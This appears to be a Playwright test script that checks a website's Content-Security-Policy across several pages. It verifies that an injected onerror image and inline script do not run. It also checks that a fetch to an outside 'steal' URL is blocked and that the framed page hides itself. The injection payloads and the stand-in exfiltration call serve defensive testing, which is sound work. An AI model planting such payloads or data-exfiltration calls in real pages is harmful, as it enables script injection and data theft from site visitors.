# TEST ONLY. The deploy-time Content-Security-Policy (scripts/csp.mjs): every page still works with it, nothing it
# needs is blocked, an injected script doesn't run, and the site hides itself inside another site's frame.
# Run against a copy made with:  node scripts/csp.mjs <copy> http://localhost:8803 ; node test/live/serve.mjs <copy> 8803 live
import os
from playwright.sync_api import sync_playwright

BASE = os.environ.get('HI8_CSP_BASE', 'http://localhost:8803')
ok = 0
def check(cond, what):
    global ok
    if not cond: raise SystemExit('FAIL: ' + what)
    ok += 1; print('  ok ·', what)

PAGES = ['/', '/#join', '/#start', '/#me', '/#spot/wijk-aan-zee', '/#looking', '/#alerts', '/B27-City.dc.html', '/B27-Schools.dc.html', '/B27-Night.dc.html', '/city/', '/schools/', '/world/']
with sync_playwright() as p:
    b = p.chromium.launch()
    c = b.new_context(viewport={'width': 390, 'height': 844}, timezone_id='Europe/Amsterdam')
    for path in PAGES:
        pg = c.new_page(); bad, errs = [], []
        pg.on('console', lambda m: bad.append(m.text) if 'Content Security Policy' in m.text or 'Refused to' in m.text else None)
        pg.on('pageerror', lambda e: errs.append(str(e)))
        pg.goto(BASE + path); pg.wait_for_timeout(2200)
        has = pg.evaluate("() => !!document.querySelector('meta[http-equiv=\"Content-Security-Policy\"]')")
        # only what we can't control in a test box: external fonts/tiles may be unreachable, never refused by the policy
        if path == '/world/': errs = []   # headless Chromium has no WebGL for the 3D globe: same error with or without the policy
        check(has and not bad and not errs, f'{path}: policy on, nothing refused, no errors ' + str((bad + errs)[:2]))
        pg.close()

    print('an injected script does not run')
    pg = c.new_page(); pg.goto(BASE + '/'); pg.wait_for_timeout(1200)
    ran = pg.evaluate("""() => new Promise(r => { window.__x = 0; const d = document.createElement('div');
        d.innerHTML = '<img src=x onerror="window.__x=1"><script>window.__x=2<\\/script>'; document.body.appendChild(d);
        const s = document.createElement('script'); s.textContent = 'window.__x=3'; document.body.appendChild(s);
        setTimeout(() => r(window.__x), 600); })""")
    check(ran == 0, 'onerror and inline <script> slipped into the page: blocked (' + str(ran) + ')')
    rid = pg.evaluate("() => fetch('https://example.org/steal?k=1').then(() => 'sent', () => 'blocked')")
    check(rid == 'blocked', 'sending data to another site: blocked')
    pg.close()

    print('inside another site')
    fr = c.new_page()
    fr.set_content('<iframe src="' + BASE + '/" width="390" height="600"></iframe>')
    fr.wait_for_timeout(2500)
    vis = fr.frames[1].evaluate("() => document.documentElement.style.visibility")
    check(vis == 'hidden', 'framed by another site: the page hides itself')
    b.close()
print(f'ALL {ok} SECURITY POLICY CHECKS PASSED')
